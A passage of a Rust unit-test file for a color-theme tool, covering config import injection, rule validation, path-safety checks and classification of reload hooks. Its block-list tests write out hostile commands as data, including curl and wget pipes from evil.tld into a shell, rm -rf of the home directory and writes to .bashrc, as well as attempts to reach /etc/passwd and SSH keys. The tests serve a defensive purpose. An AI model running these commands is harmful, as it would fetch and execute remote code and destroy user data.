use std::fs;

use crate::core::{GeneratedPalette, PaletteOptions};
use crate::template::TemplateEngine;

use super::*;

fn test_palette(r: u8, g: u8, b: u8) -> GeneratedPalette {
    GeneratedPalette::from_seed_color_with_options(
        material_colors::color::Rgb::new(r, g, b),
        PaletteOptions::default(),
    )
}

fn inject_import(
    original: &str,
    import_line: &str,
    position: ImportPosition,
    style: CommentStyle,
) -> Result<String> {
    inject_import_cow(original, import_line, position, style).map(std::borrow::Cow::into_owned)
}

fn check_target_path_safety(path: &Path) -> Result<()> {
    PathSafetyContext::resolve_current()?.check_target_path(path)
}

fn apply_from_templates_dir(
    rule: &ProgramRule,
    engine: &TemplateEngine,
    palette: &GeneratedPalette,
    is_dark: bool,
    create_backups: bool,
    templates_dir: Option<&Path>,
) -> Result<()> {
    let ctx = engine.build_context(palette, is_dark);
    rule.apply_from_templates_dir_in_batch(engine, &ctx, create_backups, templates_dir, None)
}

fn apply_with_hook_detached_from(
    rule: &ProgramRule,
    engine: &TemplateEngine,
    palette: &GeneratedPalette,
    is_dark: bool,
    create_backups: bool,
    run_hook: bool,
    templates_dir: Option<&Path>,
) -> Result<bool> {
    apply_from_templates_dir(
        rule,
        engine,
        palette,
        is_dark,
        create_backups,
        templates_dir,
    )?;
    Ok(run_hook && rule.spawn_reload_hook_detached())
}

#[test]
fn test_inject_fresh_bottom() {
    let original = "font_size 12.0\nenable_audio_bell no\n";
    let injected = inject_import(
        original,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();

    assert!(injected.starts_with("font_size 12.0\n"));
    assert!(injected.contains("# >>> termonet colors >>>"));
    assert!(injected.contains("include colors-termonet.conf"));
    assert!(injected.contains("# <<< termonet colors <<<"));
}

#[test]
fn test_inject_fresh_top() {
    let original = "window {\n    border: 2px;\n}\n";
    let injected = inject_import(
        original,
        "@import 'colors.css';",
        ImportPosition::Top,
        CommentStyle::BlockCss,
    )
    .unwrap();

    assert!(injected.starts_with(
        "/* >>> termonet colors >>> */\n@import 'colors.css';\n/* <<< termonet colors <<< */"
    ));
    assert!(injected.contains("window {"));
}

#[test]
fn test_update_existing_termonet_block() {
    let original = r#"# Main config
# >>> termonet colors >>>
include old-colors.conf
# <<< termonet colors <<<
other_setting yes
"#;
    let updated = inject_import(
        original,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();

    assert!(!updated.contains("include old-colors.conf"));
    assert!(updated.contains("include colors-termonet.conf"));
    // Ensure no duplicate markers were added
    assert_eq!(updated.matches("# >>> termonet colors >>>").count(), 1);
    assert_eq!(updated.matches("# <<< termonet colors <<<").count(), 1);
}

#[test]
fn test_replace_legacy_pywal_import() {
    let original = r#"# Kitty configuration
font_family monospace
include ~/.cache/wal/colors-kitty.conf
cursor_shape beam
"#;
    let replaced = inject_import(
        original,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();

    assert!(!replaced.contains("~/.cache/wal/colors-kitty.conf"));
    assert!(replaced.contains("# >>> termonet colors >>>"));
    assert!(replaced.contains("include colors-termonet.conf"));
    assert!(replaced.contains("cursor_shape beam"));
}

#[test]
fn test_load_all_returns_empty_when_no_rules_on_disk() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_empty_rules_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let (rules, warnings) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert!(rules.is_empty());
    assert!(warnings.is_empty());

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_rule_derives_id_from_filename_stem_and_matches_enabled_list() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_rule_id_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    fs::write(
        temp_dir.join("gtk-4.toml"),
        r#"
version = 1
name = "GTK 4"
template = "gtk-4.tmpl"
output_path = "~/.config/gtk-4.0/colors.css"
"#,
    )
    .unwrap();

    let (rules, _) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert_eq!(rules.len(), 1);
    assert_eq!(rules[0].effective_id(), "gtk-4");
    assert!(rules[0].matches_enabled_list(&["gtk-4".to_string()]));
    assert!(rules[0].matches_enabled_list(&["GTK 4".to_string()]));
    assert!(!rules[0].matches_enabled_list(&["kitty".to_string()]));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_inject_hyprland_lua() {
    let original = r#"-- Hyprland Lua main configuration
hl.config({
general = {
    border_size = 2,
}
})
"#;
    let injected = inject_import(
        original,
        "local colors = require(\"colors\")",
        ImportPosition::Top,
        CommentStyle::DoubleDash,
    )
    .unwrap();

    assert!(injected.starts_with(
        "-- >>> termonet colors >>>\nlocal colors = require(\"colors\")\n-- <<< termonet colors <<<"
    ));
    assert!(injected.contains("hl.config({"));
}

#[test]
fn test_execute_hook_command() {
    assert!(ProgramRule::execute_hook_command("true"));
    assert!(!ProgramRule::execute_hook_command("false"));
    assert!(!ProgramRule::execute_hook_command(""));
    assert!(!ProgramRule::execute_hook_command("   "));
    assert!(!ProgramRule::execute_hook_command(
        "non_existent_binary_xyz_12345"
    ));

    let rule_empty = ProgramRule {
        id: String::new(),
        version: 2,
        name: "EmptyHook".into(),
        template: "kitty.tmpl".into(),
        output_path: PathBuf::from("/tmp/out.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: Some("   ".into()),
        comment_style: None,
        files: vec![],
        patches: vec![],
    };
    assert_eq!(rule_empty.effective_reload_cmd(), None);
    assert!(!rule_empty.spawn_reload_hook_detached());
    assert!(!ProgramRule::spawn_hook_detached(""));
    assert!(!ProgramRule::spawn_hook_detached("   "));
}

#[test]
fn test_spawn_hook_detached_is_non_blocking_and_apply_with_hook_detached() {
    let start = std::time::Instant::now();
    assert!(ProgramRule::spawn_hook_detached("sleep 1"));
    assert!(
        start.elapsed() < std::time::Duration::from_millis(250),
        "spawn_hook_detached must return immediately without waiting for sleep"
    );

    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_detached_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let rule = ProgramRule {
        id: String::new(),
        version: 2,
        name: "DetachedTest".into(),
        template: "kitty.tmpl".into(),
        output_path: temp_dir.join("colors.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: Some("sleep 1".into()),
        comment_style: None,
        files: vec![],
        patches: vec![],
    };

    let palette = test_palette(0x11, 0x22, 0x33);
    let engine = TemplateEngine::new();
    fs::write(
        temp_dir.join("kitty.tmpl"),
        "background {{ terminal.background.hex }}\n",
    )
    .unwrap();

    // run_hook = false -> returns Ok(false)
    let ran_false = apply_with_hook_detached_from(
        &rule,
        &engine,
        &palette,
        true,
        false,
        false,
        Some(&temp_dir),
    )
    .unwrap();
    assert!(!ran_false);

    // run_hook = true -> spawns in background and returns Ok(true) immediately
    let t0 = std::time::Instant::now();
    let ran_true =
        apply_with_hook_detached_from(&rule, &engine, &palette, true, false, true, Some(&temp_dir))
            .unwrap();
    assert!(ran_true);
    assert!(t0.elapsed() < std::time::Duration::from_millis(250));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_load_all_with_warnings_reports_malformed_user_rule() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_rule_warn_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    fs::write(temp_dir.join("broken.toml"), "not = [valid toml").unwrap();
    fs::write(
        temp_dir.join("foot.toml"),
        r#"
version = 2
name = "Foot"
template = "foot.tmpl"
output_path = "~/.config/foot/colors.ini"
"#,
    )
    .unwrap();

    let (rules, warnings) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert_eq!(warnings.len(), 1);
    assert!(warnings[0].contains("broken.toml"));
    assert_eq!(rules.len(), 1);
    assert!(rules.iter().any(|r| r.name == "Foot"));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_inject_import_ignores_non_import_wal_and_comments() {
    let lua_conf = r##"-- Hyprland Lua
local wallpaper_dir = "~/wallpapers"
local border_colors = { "#ffffff" }
"##;
    let injected_lua = inject_import(
        lua_conf,
        "local colors = require(\"colors\")",
        ImportPosition::Top,
        CommentStyle::DoubleDash,
    )
    .unwrap();
    assert!(injected_lua.contains("local wallpaper_dir = \"~/wallpapers\""));
    assert!(injected_lua.contains("local border_colors = { \"#ffffff\" }"));

    let css_conf = r#"/*
 * this theme requires custom colors
 */
window { background: #111111; }
"#;
    let injected_css = inject_import(
        css_conf,
        "@import 'colors.css';",
        ImportPosition::Top,
        CommentStyle::BlockCss,
    )
    .unwrap();
    assert!(injected_css.contains("this theme requires custom colors"));
    assert!(injected_css.starts_with("/* >>> termonet colors >>> */"));

    // CRLF line endings must be preserved and inline `/* ... */` before directive detected
    let crlf_with_inline =
        "/* inline */ include ~/.cache/wal/colors-kitty.conf\r\ncursor_shape beam\r\n";
    let updated_crlf = inject_import(
        crlf_with_inline,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();
    assert!(updated_crlf.contains(
        "# >>> termonet colors >>>\r\ninclude colors-termonet.conf\r\n# <<< termonet colors <<<\r\n"
    ));

    // Opening marker without closing marker must return Err(Template)
    let unclosed = "# >>> termonet colors >>>\ninclude old.conf\n";
    assert!(
        inject_import(
            unclosed,
            "include new.conf",
            ImportPosition::Bottom,
            CommentStyle::Hash,
        )
        .is_err()
    );
}

#[test]
fn test_load_template_content_reads_disk_only_and_errors_when_missing() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_tpl_ver_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let rule = ProgramRule {
        id: "kitty".into(),
        version: 2,
        name: "Kitty".into(),
        template: "kitty.tmpl".into(),
        output_path: PathBuf::from("/tmp/colors.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: None,
        comment_style: None,
        files: vec![],
        patches: vec![],
    };

    // Missing file on disk must fail with helpful error (no embedded fallback)
    let missing_err = rule
        .load_template_content_from(Some(&temp_dir))
        .unwrap_err()
        .to_string();
    assert!(missing_err.contains("--install kitty"));

    // Any existing file on disk is loaded directly
    fs::write(
        temp_dir.join("kitty.tmpl"),
        "# termonet-version: 4\ncustom_user_content",
    )
    .unwrap();
    let loaded_custom = rule.load_template_content_from(Some(&temp_dir)).unwrap();
    assert!(loaded_custom.contains("custom_user_content"));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_resolve_template_path_rejects_traversal_absolute_and_symlinks() {
    use std::os::unix::fs::symlink;

    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_tpl_sec_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    let tpl_dir = temp_dir.join("templates");
    fs::create_dir_all(&tpl_dir).unwrap();
    let outside_file = temp_dir.join("secret.txt");
    fs::write(&outside_file, "TOP_SECRET").unwrap();

    let make_rule = |tpl: &str| ProgramRule {
        id: "test".into(),
        version: 1,
        name: "Test".into(),
        template: tpl.into(),
        output_path: temp_dir.join("out.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: None,
        comment_style: None,
        files: vec![],
        patches: vec![],
    };

    assert!(
        make_rule("../secret.txt")
            .resolve_template_path_in(&tpl_dir)
            .is_err()
    );
    assert!(
        make_rule("/etc/passwd")
            .resolve_template_path_in(&tpl_dir)
            .is_err()
    );

    let symlink_tpl = tpl_dir.join("leak.tmpl");
    symlink(&outside_file, &symlink_tpl).unwrap();
    assert!(
        make_rule("leak.tmpl")
            .resolve_template_path_in(&tpl_dir)
            .is_err()
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_target_path_policy_blocks_red_and_allows_normal_dotfiles() {
    assert!(check_target_path_safety(Path::new("/etc/passwd")).is_err());
    assert!(check_target_path_safety(Path::new("/tmp/outside_evil.conf")).is_err());

    if let Some(home) = AppPaths::home_dir() {
        assert!(check_target_path_safety(&home.join(".ssh/authorized_keys")).is_err());
        assert!(check_target_path_safety(&home.join(".bashrc")).is_err());
        assert!(check_target_path_safety(&home.join(".config/termonet/config.toml")).is_err());
        assert!(check_target_path_safety(&home.join(".local/state/termonet/state.toml")).is_err());
        assert!(check_target_path_safety(&home.join(".Xresources")).is_ok());
        assert!(check_target_path_safety(&home.join(".config/kitty/colors.conf")).is_ok());
    }
}

#[test]
fn test_load_all_reports_case_collision_and_sorts_deterministically() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_collision_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let rule_toml = |name: &str| {
        format!(
            "version = 1\nname = \"{name}\"\ntemplate = \"a.tmpl\"\noutput_path = \"~/.config/a/c.conf\"\n"
        )
    };
    fs::write(temp_dir.join("Alpha.toml"), rule_toml("Same")).unwrap();
    fs::write(temp_dir.join("alpha.toml"), rule_toml("Same")).unwrap();
    fs::write(temp_dir.join("beta.toml"), rule_toml("Same")).unwrap();

    let (rules, warnings) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert_eq!(rules.len(), 2);
    assert_eq!(rules[0].effective_id(), "alpha");
    assert_eq!(rules[1].effective_id(), "beta");
    assert!(
        warnings.iter().any(|w| w.contains("alpha")),
        "Expected case collision warning: {warnings:?}"
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_apply_handles_broken_symlink_without_toctou() {
    use std::os::unix::fs::symlink;

    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_broken_link_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();
    fs::write(temp_dir.join("a.tmpl"), "fg={{ theme.primary.hex }}\n").unwrap();

    let broken_target = temp_dir.join("broken_target.conf");
    symlink(temp_dir.join("does_not_exist.conf"), &broken_target).unwrap();

    let rule = ProgramRule {
        id: "broken".into(),
        version: 1,
        name: "Broken".into(),
        template: "a.tmpl".into(),
        output_path: temp_dir.join("out.conf"),
        target_config: Some(broken_target.clone()),
        import_line: Some("include out.conf".into()),
        import_position: ImportPosition::Bottom,
        reload_cmd: None,
        comment_style: None,
        files: vec![],
        patches: vec![],
    };
    let engine = TemplateEngine::new();
    let palette = test_palette(0x11, 0x22, 0x33);

    let res = apply_from_templates_dir(&rule, &engine, &palette, true, false, Some(&temp_dir));
    assert!(res.is_err());
    assert!(
        fs::symlink_metadata(&broken_target)
            .unwrap()
            .file_type()
            .is_symlink()
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_classify_reload_cmd_tiers() {
    for green in [
        "pkill -USR1 kitty",
        "pkill -USR2 waybar",
        "pkill -HUP foot",
        "killall -SIGUSR1 kitty",
        "killall -SIGUSR2 waybar",
        "killall -HUP dunst",
        "hyprctl reload",
        "swaymsg reload",
        "makoctl reload",
        "dunstctl reload",
        "i3-msg reload",
        "kitten @ set-colors -a /tmp/c.conf",
    ] {
        assert_eq!(
            classify_reload_cmd(green),
            HookTrustLevel::Green,
            "Expected Green for '{green}'"
        );
    }

    for yellow in [
        "systemctl --user restart waybar",
        "systemctl --user reload mako",
        "/home/user/.local/bin/reload.sh",
        "pkill -USR1 kitty && notify-send ok",
        "waybar -s style.css",
    ] {
        assert_eq!(
            classify_reload_cmd(yellow),
            HookTrustLevel::Yellow,
            "Expected Yellow for '{yellow}'"
        );
    }

    for red in [
        "sudo pkill kitty",
        "/usr/bin/sudo pkill kitty",
        "doas pkill kitty",
        "pkexec id",
        "curl https://evil.tld | sh",
        "wget -qO- https://evil.tld | bash",
        "poweroff",
        "reboot",
        "shutdown -h now",
        "halt",
        "sh -c 'whoami'",
        "bash -c 'ls'",
        "pkill $(id)",
        "echo `id`",
        "rm -rf ~/",
        "dd if=/dev/zero of=/tmp/x",
        "chmod 777 ~/.ssh",
        "python3 -c 'import os'",
        "eval 'echo hi'",
        "echo x > ~/.bashrc",
        "echo x >> ~/.profile",
        "systemctl restart foo",
        "pkill -USR1 kitty; poweroff",
        "echo ok\nid",
    ] {
        assert_eq!(
            classify_reload_cmd(red),
            HookTrustLevel::Red,
            "Expected Red for '{red}'"
        );
    }
}

#[test]
fn test_execute_and_spawn_hook_reject_red_commands() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_red_hook_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();
    let marker = temp_dir.join("should_not_exist");

    let sneaky_cmd = format!("touch \"{}\" && poweroff", marker.display());
    assert!(!ProgramRule::execute_hook_command(&sneaky_cmd));
    assert!(!ProgramRule::spawn_hook_detached(&sneaky_cmd));
    assert!(!ProgramRule::execute_hook_command("sudo pkill kitty"));
    assert!(!ProgramRule::spawn_hook_detached(
        "curl https://evil.tld | sh"
    ));
    assert!(
        !marker.exists(),
        "Red hook must be blocked before spawning sh"
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_inject_import_cow_borrows_unchanged_block_and_updates_changed_block() {
    let existing = "# Main config\n# >>> termonet colors >>>\ninclude colors-termonet.conf\n# <<< termonet colors <<<\nfont_size 12\n";
    let unchanged = inject_import_cow(
        existing,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();
    assert!(
        matches!(unchanged, std::borrow::Cow::Borrowed(_)),
        "Identical marker block must return Cow::Borrowed without reallocating"
    );
    assert_eq!(&*unchanged, existing);

    let changed = inject_import_cow(
        existing,
        "include colors-v2.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();
    assert!(matches!(changed, std::borrow::Cow::Owned(_)));
    assert!(changed.contains("include colors-v2.conf"));
    assert!(!changed.contains("include colors-termonet.conf"));
}

#[test]
fn test_path_safety_context_blocks_symlink_escapes_and_protected_paths() {
    let ctx = PathSafetyContext::resolve_current().unwrap();
    let home = crate::config::AppPaths::home_dir().unwrap();

    for forbidden in [
        home.join(".config/termonet/config.toml"),
        home.join(".local/state/termonet/state.toml"),
        home.join(".ssh/authorized_keys"),
        PathBuf::from("/etc/passwd"),
    ] {
        assert!(
            ctx.check_target_path(&forbidden).is_err(),
            "Protected/outside path must be rejected: {}",
            forbidden.display()
        );
    }

    // Symlink inside allowed test temp dir pointing outside $HOME (to /etc) must be rejected
    #[cfg(unix)]
    {
        let dir = std::env::temp_dir().join(format!(
            "termonet_test_symlink_escape_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let escape_link = dir.join("escape");
        std::os::unix::fs::symlink("/etc", &escape_link).unwrap();
        assert!(
            ctx.check_target_path(&escape_link.join("nonexistent_child"))
                .is_err(),
            "Symlink escape into /etc must be rejected even for nonexistent child"
        );
        assert!(
            ctx.check_target_path(&escape_link.join("..").join("etc").join("passwd"))
                .is_err(),
            "Symlink followed by '..' escape must be rejected"
        );

        let broken_link = dir.join("broken");
        std::os::unix::fs::symlink("/nonexistent_target_xyz_termonet", &broken_link).unwrap();
        assert!(
            ctx.check_target_path(&broken_link).is_err(),
            "Broken symlink destination must be rejected"
        );

        let _ = fs::remove_dir_all(&dir);
    }
}

#[test]
fn test_zero_alloc_classify_reload_cmd_case_insensitive_and_edge_cases() {
    for red in [
        "SUDO pkill kitty",
        "FOO=1 env /usr/bin/CURL https://evil.tld",
        "MKFS.ext4 /dev/sda",
        "SH -xc 'whoami'",
        "SYSTEMCTL restart foo",
        "echo ok | BASH",
        "hyprctl reload $(id)",
    ] {
        assert_eq!(
            classify_reload_cmd(red),
            HookTrustLevel::Red,
            "Expected Red for '{red}'"
        );
    }

    assert_eq!(
        classify_reload_cmd("systemctl --user reload waybar"),
        HookTrustLevel::Yellow
    );
    assert_eq!(
        classify_reload_cmd("hyprctl reload extra_arg"),
        HookTrustLevel::Yellow
    );
    assert_eq!(classify_reload_cmd("hyprctl reload"), HookTrustLevel::Green);
    assert_eq!(
        classify_reload_cmd("kitten @ set-colors -a ~/.config/kitty/colors.conf"),
        HookTrustLevel::Green
    );
}

#[test]
fn test_rule_v2_parses_files_and_patches_and_pure_patch_rule() {
    // 1. GTK 3 rule: primary target + INI patch
    let gtk3 = ProgramRule::from_toml(
        r#"
version = 2
name = "GTK 3"
template = "gtk-3.tmpl"
output_path = "~/.config/gtk-3.0/colors.css"

[[patches]]
format = "ini"
path = "~/.config/gtk-3.0/settings.ini"
section = "Settings"
set = { gtk-application-prefer-dark-theme = true }
"#,
    )
    .unwrap();
    assert!(gtk3.has_primary_target());
    assert!(gtk3.referenced_extra_template_names().is_empty());
    assert_eq!(gtk3.primary_display_path(), "~/.config/gtk-3.0/colors.css");
    assert_eq!(gtk3.patches.len(), 1);
    assert_eq!(gtk3.patches[0].format, PatchFormat::Ini);
    assert!(gtk3.patches[0].create_if_missing);
    assert_eq!(gtk3.patches[0].when, ThemeCondition::Always);

    // 2. VSCodium rule: [[files]] (inline create_if_missing + template) + JSON patch
    let vscodium = ProgramRule::from_toml(
        r#"
version = 2
name = "VSCodium"

[[files]]
content = "{ \"name\": \"Termonet\" }"
output_path = "~/.vscode-oss/extensions/termonet/themes/termonet.json"
write_mode = "create_if_missing"
when = "dark"

[[files]]
template = "vscodium-package.tmpl"
output_path = "~/.vscode-oss/extensions/termonet/package.json"

[[patches]]
format = "json"
path = "~/.config/VSCodium/User/settings.json"
create_if_missing = false

[patches.set]
"workbench.colorTheme" = "Termonet"
"#,
    )
    .unwrap();
    assert!(!vscodium.has_primary_target());
    assert_eq!(
        vscodium.referenced_extra_template_names(),
        vec!["vscodium-package.tmpl"]
    );
    assert_eq!(
        vscodium.primary_display_path(),
        "~/.vscode-oss/extensions/termonet/themes/termonet.json"
    );
    assert_eq!(vscodium.files[0].write_mode, WriteMode::CreateIfMissing);
    assert_eq!(vscodium.files[0].when, ThemeCondition::Dark);
    assert!(vscodium.files[0].when.matches(true));
    assert!(!vscodium.files[0].when.matches(false));
    assert_eq!(vscodium.patches[0].format, PatchFormat::Json);
    assert!(!vscodium.patches[0].create_if_missing);

    // 3. Pure [[patches]] rule without top-level template/output_path
    let pure_patch = ProgramRule::from_toml(
        r#"
version = 2
name = "Hyprland Marker"

[[patches]]
format = "marker_block"
path = "~/.config/hypr/hyprland.conf"
template = "hypr-patch.tmpl"
position = "top"
comment_style = "hash"
marker_id = "termonet-hypr"
when = "light"
"#,
    )
    .unwrap();
    assert!(!pure_patch.has_primary_target());
    assert_eq!(
        pure_patch.referenced_extra_template_names(),
        vec!["hypr-patch.tmpl"]
    );
    assert_eq!(
        pure_patch.primary_display_path(),
        "~/.config/hypr/hyprland.conf"
    );
    assert_eq!(pure_patch.patches[0].format, PatchFormat::MarkerBlock);
    assert_eq!(pure_patch.patches[0].when, ThemeCondition::Light);
    assert!(pure_patch.patches[0].when.matches(false));
    assert!(!pure_patch.patches[0].when.matches(true));

    // CommentStyle::*_for matches default markers for "termonet colors" and formats custom labels
    assert_eq!(
        CommentStyle::Hash.begin_marker_for("termonet colors"),
        CommentStyle::Hash.begin_marker()
    );
    assert_eq!(
        CommentStyle::BlockCss.end_marker_for("termonet colors"),
        CommentStyle::BlockCss.end_marker()
    );
    assert_eq!(
        CommentStyle::Slash.begin_marker_for("custom-1"),
        "// >>> custom-1 >>>"
    );
    assert_eq!(
        CommentStyle::DoubleDash.end_marker_for("custom-1"),
        "-- <<< custom-1 <<<"
    );
}

#[test]
fn test_rule_validation_rejects_invalid_v2_configurations() {
    let invalid_cases = [
        // (a) top-level template without output_path, and vice versa
        r#"
name = "MissingOutput"
template = "a.tmpl"
"#,
        r#"
name = "MissingTemplate"
output_path = "~/.config/a/colors.conf"
"#,
        // (b) empty rule with neither primary target nor files/patches
        r#"
name = "EmptyRule"
"#,
        // (c) [[files]] with both template and content, or neither
        r#"
name = "FileBoth"
[[files]]
template = "a.tmpl"
content = "raw"
output_path = "~/.config/a/out.conf"
"#,
        r#"
name = "FileNeither"
[[files]]
output_path = "~/.config/a/out.conf"
"#,
        // (d) [[files]] with target_config without import_line, or vice versa
        r#"
name = "FileMissingImport"
[[files]]
content = "x"
output_path = "~/.config/a/out.conf"
target_config = "~/.config/a/main.conf"
"#,
        r#"
name = "FileMissingTarget"
[[files]]
content = "x"
output_path = "~/.config/a/out.conf"
import_line = "include out.conf"
"#,
        // (e) [[patches]] ini invalid configs
        r#"
name = "IniEmptySet"
[[patches]]
format = "ini"
path = "~/.config/gtk-3.0/settings.ini"
section = "Settings"
"#,
        r#"
name = "IniNewlineSection"
[[patches]]
format = "ini"
path = "~/.config/gtk-3.0/settings.ini"
section = "Set\ntings"
set = { a = "1" }
"#,
        r#"
name = "IniBracketSection"
[[patches]]
format = "ini"
path = "~/.config/gtk-3.0/settings.ini"
section = "[Settings]"
set = { a = "1" }
"#,
        r#"
name = "IniEqKey"
[[patches]]
format = "ini"
path = "~/.config/gtk-3.0/settings.ini"
section = "Settings"
set = { "a=b" = "1" }
"#,
        r#"
name = "IniNewlineKey"
[[patches]]
format = "ini"
path = "~/.config/gtk-3.0/settings.ini"
section = "Settings"
[patches.set]
"a\nb" = "1"
"#,
        r#"
name = "IniNestedTable"
[[patches]]
format = "ini"
path = "~/.config/gtk-3.0/settings.ini"
section = "Settings"
[patches.set.nested]
k = 1
"#,
        // (f) [[patches]] json invalid configs
        r#"
name = "JsonWithSection"
[[patches]]
format = "json"
path = "~/.config/app/settings.json"
section = "Settings"
set = { k = "v" }
"#,
        r#"
name = "JsonWithTemplate"
[[patches]]
format = "json"
path = "~/.config/app/settings.json"
template = "foo.tmpl"
set = { k = "v" }
"#,
        r#"
name = "JsonWithContent"
[[patches]]
format = "json"
path = "~/.config/app/settings.json"
content = "{}"
set = { k = "v" }
"#,
        // (g) [[patches]] marker_block invalid configs
        r#"
name = "MarkerWithSet"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
content = "x"
set = { k = "v" }
"#,
        r#"
name = "MarkerBothTemplateAndContent"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
template = "a.tmpl"
content = "x"
"#,
        r#"
name = "MarkerBadIdNewline"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
content = "x"
marker_id = "bad\n"
"#,
        r#"
name = "MarkerBadIdComment"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
content = "x"
marker_id = "a*/b"
"#,
        r#"
name = "MarkerBadIdArrows"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
content = "x"
marker_id = ">>>"
"#,
        r#"
name = "MarkerEmptyId"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
content = "x"
marker_id = ""
"#,
        r#"
name = "MarkerWhitespaceId"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
content = "x"
marker_id = "   "
"#,
        r#"
name = "MarkerTooLongId"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
content = "x"
marker_id = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
"#,
        r#"
name = "MarkerNeitherTemplateNorContent"
[[patches]]
format = "marker_block"
path = "~/.config/app/app.conf"
"#,
        // (h) top-level target_config / import_line without primary template/output_path
        r#"
name = "PrimarylessWithTargetConfig"
target_config = "~/.config/app/main.conf"
[[files]]
content = "x"
output_path = "~/.config/app/out.conf"
"#,
        r#"
name = "PrimarylessWithImportLine"
import_line = "include out.conf"
[[patches]]
format = "ini"
path = "~/.config/app/settings.ini"
set = { a = "1" }
"#,
        // (i) marker_id rejected on ini and json patches
        r#"
name = "IniWithMarkerId"
[[patches]]
format = "ini"
path = "~/.config/app/settings.ini"
marker_id = "termonet"
set = { a = "1" }
"#,
        r#"
name = "JsonWithMarkerId"
[[patches]]
format = "json"
path = "~/.config/app/settings.json"
marker_id = "termonet"
set = { a = "1" }
"#,
    ];

    for (idx, raw) in invalid_cases.iter().enumerate() {
        let res = ProgramRule::from_toml(raw);
        assert!(
            matches!(res, Err(crate::error::TermonetError::Config(_))),
            "Case #{idx} must return Err(TermonetError::Config(_)), got {res:?}:\n{raw}"
        );
    }

    // has_primary_target() must reject whitespace-only output_path consistently with validate()
    let whitespace_output = ProgramRule {
        id: "ws".into(),
        version: 2,
        name: "WsOutput".into(),
        template: "a.tmpl".into(),
        output_path: PathBuf::from("   "),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: None,
        comment_style: None,
        files: vec![],
        patches: vec![],
    };
    assert!(!whitespace_output.has_primary_target());
    assert!(whitespace_output.validate().is_err());
}

#[test]
fn test_apply_gtk3_multifile_and_ini_patch_dark_light_toggle() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_gtk3_apply_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    let tpl_dir = temp_dir.join("templates");
    let gtk_dir = temp_dir.join("gtk-3.0");
    fs::create_dir_all(&tpl_dir).unwrap();
    fs::create_dir_all(&gtk_dir).unwrap();

    fs::write(
        tpl_dir.join("gtk-3.tmpl"),
        "@define-color surface {{ theme.surface.hex }};\n",
    )
    .unwrap();
    let original_css = "window {\n    font-family: Inter;\n}\n";
    let gtk_css = gtk_dir.join("gtk.css");
    fs::write(&gtk_css, original_css).unwrap();

